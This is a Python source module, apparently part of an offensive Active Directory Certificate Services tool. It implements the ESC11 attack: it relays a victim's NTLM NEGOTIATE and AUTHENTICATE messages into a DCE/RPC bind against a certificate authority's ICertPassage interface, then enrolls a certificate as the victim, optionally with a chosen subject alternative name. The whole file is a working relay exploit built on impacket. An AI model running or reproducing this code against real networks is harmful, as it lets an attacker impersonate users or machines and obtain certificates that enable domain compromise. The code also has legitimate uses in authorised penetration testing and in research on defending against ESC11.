"""Certificate enrollment over a relayed NTLM authentication to MS-ICPR over RPC (ESC11).

A DCE/RPC connection is authenticated by its bind: the victim's NTLM NEGOTIATE travels in
the bind, the CA's CHALLENGE comes back in the bind acknowledgement, and the victim's
AUTHENTICATE completes it in an AUTH3. The relay holds no session key, so it can neither
sign nor seal, and the connection is bound at the connect authentication level. A CA that
enforces packet privacy on ICertPassage (IF_ENFORCEENCRYPTICERTREQUEST) refuses such a
request, which is exactly the setting ESC11 is about.

The private key never reaches this module: the caller supplies a PKCS#10 request and
receives the issued certificate.
"""

from __future__ import annotations

from contextlib import suppress
from typing import Any

from impacket.dcerpc.v5 import epm, icpr, transport
from impacket.dcerpc.v5.ndr import NDRCALL
from impacket.dcerpc.v5.rpcrt import (
    MSRPC_AUTH3,
    MSRPC_BIND,
    MSRPC_BINDACK,
    RPC_C_AUTHN_LEVEL_CONNECT,
    RPC_C_AUTHN_WINNT,
    SEC_TRAILER,
    CtxItem,
    DCERPC_v5,
    MSRPCBind,
    MSRPCBindAck,
    MSRPCHeader,
)

from ce2t.exceptions import ConfigurationError, TransportError
from ce2t.models.certificate import Disposition, EnrollmentOutcome
from ce2t.transport.enrollment.icpr_worker import attributes, blob, outcome
from ce2t.transport.rpc_worker import error_code, error_text

PROTOCOL = "ncacn_ip_tcp"
ENDPOINT_MAPPER_PORT = 135
# Bounds the connection attempts and every later read on the same socket.
TIMEOUT = 15
# impacket's own client numbers its security context this way; any constant serves.
AUTH_CONTEXT_ID = 79231
# No interface implements this operation, so the answer only tells whether the
# connection is authenticated: an AUTH3 is never acknowledged on its own.
PROBE_OPERATION = 255
OPERATION_OUT_OF_RANGE = "nca_s_op_rng_error"
ACCESS_DENIED_FAULT = "rpc_s_access_denied"
# The RPC fault status and the HRESULT a CA may answer a refused request with.
ACCESS_DENIED_CODES = frozenset({0x00000005, 0x80070005})


class _Probe(NDRCALL):  # type: ignore[misc]
    opnum = PROBE_OPERATION
    structure = ()


class _RelayedDce(DCERPC_v5):  # type: ignore[misc]
    """A DCE/RPC client whose NTLM messages come from a victim, not from credentials."""

    def bind_relayed(self, interface: bytes, negotiate_message: bytes) -> bytes:
        """Bind with the victim's NTLM NEGOTIATE and return the server's CHALLENGE."""
        bind = MSRPCBind()
        item = CtxItem()
        item["AbstractSyntax"] = interface
        item["TransferSyntax"] = self.transfer_syntax
        item["ContextID"] = 0
        item["TransItems"] = 1
        bind.addCtxItem(item)
        packet = MSRPCHeader()
        packet["type"] = MSRPC_BIND
        packet["pduData"] = bind.getData()
        packet["call_id"] = 0
        trailer = _trailer()
        # The security trailer must start on a four-byte boundary.
        pad = (4 - len(packet.get_packet()) % 4) % 4
        if pad:
            packet["pduData"] += b"\xff" * pad
            trailer["auth_pad_len"] = pad
        packet["sec_trailer"] = trailer
        packet["auth_data"] = negotiate_message
        self._transport.send(packet.get_packet())
        response = MSRPCHeader(self._transport.recv())
        if response["type"] != MSRPC_BINDACK:
            raise TransportError("The CA refused the relayed bind to its ICPR interface")
        acknowledgement = MSRPCBindAck(response.getData())
        if any(item["Result"] != 0 for item in acknowledgement.getCtxItems()):
            raise TransportError("The CA endpoint does not accept the ICPR interface")
        challenge = bytes(acknowledgement["auth_data"])
        if not challenge:
            raise TransportError("The CA returned no NTLM challenge for the relayed bind")
        self.set_max_tfrag(acknowledgement["max_rfrag"])
        return challenge

    def authenticate_relayed(self, authenticate_message: bytes) -> None:
        """Finish the bind with the victim's NTLM AUTHENTICATE; the server sends no reply."""
        packet = MSRPCHeader()
        packet["type"] = MSRPC_AUTH3
        # Four bytes of padding the server ignores precede the trailer (MS-RPCE 2.2.2.10).
        packet["pduData"] = b"    "
        packet["sec_trailer"] = _trailer()
        packet["auth_data"] = authenticate_message
        packet["call_id"] = 0
        self._transport.send(packet.get_packet(), forceWriteAndx=1)


class IcprEnrollment:
    """One ICertPassage connection whose NTLM authentication is supplied by a relayed victim."""

    def __init__(self, host: str, ca_name: str, *, address: str = "") -> None:
        if not host:
            raise ConfigurationError("The CA host for the ICPR relay is not known")
        if not ca_name:
            raise ConfigurationError("The CA name for the ICPR request is not known")
        self.host = host
        self._target = address or host
        self._ca_name = ca_name
        self._binding = ""
        self._dce: Any = None

    def negotiate(self) -> str:
        """Find the ICPR endpoint and confirm it accepts connections, before a victim is spent.

        The connection is closed again: the victim may take as long as TIMEOUT to arrive,
        and the relayed bind then opens its own.
        """
        mapper = None
        try:
            mapper = _connect(f"{PROTOCOL}:{self._target}[{ENDPOINT_MAPPER_PORT}]")
            binding = epm.hept_map(
                self._target, icpr.MSRPC_UUID_ICPR, protocol=PROTOCOL, dce=mapper
            )
        except Exception as exc:
            raise TransportError(
                f"The endpoint mapper of {self.host} named no ICPR endpoint "
                f"({type(exc).__name__})"
            ) from exc
        finally:
            _disconnect(mapper)
        self._binding = str(binding)
        try:
            _disconnect(_connect(self._binding))
        except Exception as exc:
            raise TransportError(
                f"The ICPR endpoint {self._binding} is unreachable ({type(exc).__name__})"
            ) from exc
        return self._binding

    def challenge(self, negotiate_message: bytes) -> bytes:
        """Forward the victim's NTLM NEGOTIATE and return the CA's CHALLENGE."""
        binding = self._binding or self.negotiate()
        try:
            self._dce = _connect(binding, relayed=True)
            return bytes(self._dce.bind_relayed(icpr.MSRPC_UUID_ICPR, negotiate_message))
        except TransportError:
            raise
        except Exception as exc:
            raise TransportError(
                f"The relayed bind to {binding} failed ({type(exc).__name__})"
            ) from exc

    def complete(self, authenticate_message: bytes) -> None:
        """Forward the victim's NTLM AUTHENTICATE, authenticating this connection as them."""
        if self._dce is None:
            raise TransportError("The relayed challenge must be requested before completing it")
        try:
            self._dce.authenticate_relayed(authenticate_message)
            self._dce.request(_Probe())
        except Exception as exc:
            fault = _fault(exc)
            # The operation does not exist, and being told so means the bind was accepted.
            if fault == OPERATION_OUT_OF_RANGE:
                return
            if fault == ACCESS_DENIED_FAULT:
                raise TransportError(
                    "The CA rejected the relayed authentication on its ICPR interface"
                ) from exc
            raise TransportError(
                f"The relayed authentication could not be confirmed ({type(exc).__name__})"
            ) from exc

    def enroll(self, csr: bytes, template: str, san: str = "") -> EnrollmentOutcome:
        """Submit a certificate request on the authenticated connection."""
        if self._dce is None:
            raise TransportError("The connection was not authenticated before enrolling")
        request = icpr.CertServerRequest()
        request["dwFlags"] = 0
        request["pwszAuthority"] = icpr.checkNullString(self._ca_name)
        request["pdwRequestId"] = 0
        values = attributes({"template": template})
        if san:
            values = f"{values}\n{san}"
        request["pctbAttribs"] = blob(icpr.checkNullString(values).encode("utf-16le"))
        request["pctbRequest"] = blob(csr)
        try:
            result = outcome(self._dce.request(request))
        except Exception as exc:
            if _fault(exc) == ACCESS_DENIED_FAULT or error_code(exc) in ACCESS_DENIED_CODES:
                error = (
                    "The CA denied the request made with the relayed authentication. A "
                    "request without packet privacy is refused when the CA enforces "
                    "IF_ENFORCEENCRYPTICERTREQUEST, which closes ESC11"
                )
            else:
                error = error_text("Certificate enrollment", exc)
            return EnrollmentOutcome(disposition=Disposition.FAILED, errors=(error,))
        certificate = result["certificate"]
        return EnrollmentOutcome(
            disposition=Disposition(result["disposition"]),
            request_id=int(result["request_id"]),
            message=str(result["message"]),
            certificate=bytes.fromhex(certificate) if certificate else None,
        )

    def close(self) -> None:
        _disconnect(self._dce)
        self._dce = None


def _connect(binding: str, *, relayed: bool = False) -> Any:
    """Open a transport; only the relayed one is told it will carry an authentication."""
    rpc_transport = transport.DCERPCTransportFactory(binding)
    rpc_transport.set_connect_timeout(TIMEOUT)
    if not relayed:
        dce = rpc_transport.get_dce_rpc()
    else:
        dce = _RelayedDce(rpc_transport)
        dce.set_auth_level(RPC_C_AUTHN_LEVEL_CONNECT)
    dce.connect()
    return dce


def _trailer() -> Any:
    trailer = SEC_TRAILER()
    trailer["auth_type"] = RPC_C_AUTHN_WINNT
    trailer["auth_level"] = RPC_C_AUTHN_LEVEL_CONNECT
    trailer["auth_ctx_id"] = AUTH_CONTEXT_ID
    return trailer


def _fault(exc: Exception) -> str:
    """The RPC fault name impacket attached, compared against constants and never shown."""
    name = getattr(exc, "error_string", None)
    return name if isinstance(name, str) else ""


def _disconnect(dce: Any) -> None:
    if dce is not None:
        with suppress(Exception):
            dce.disconnect()
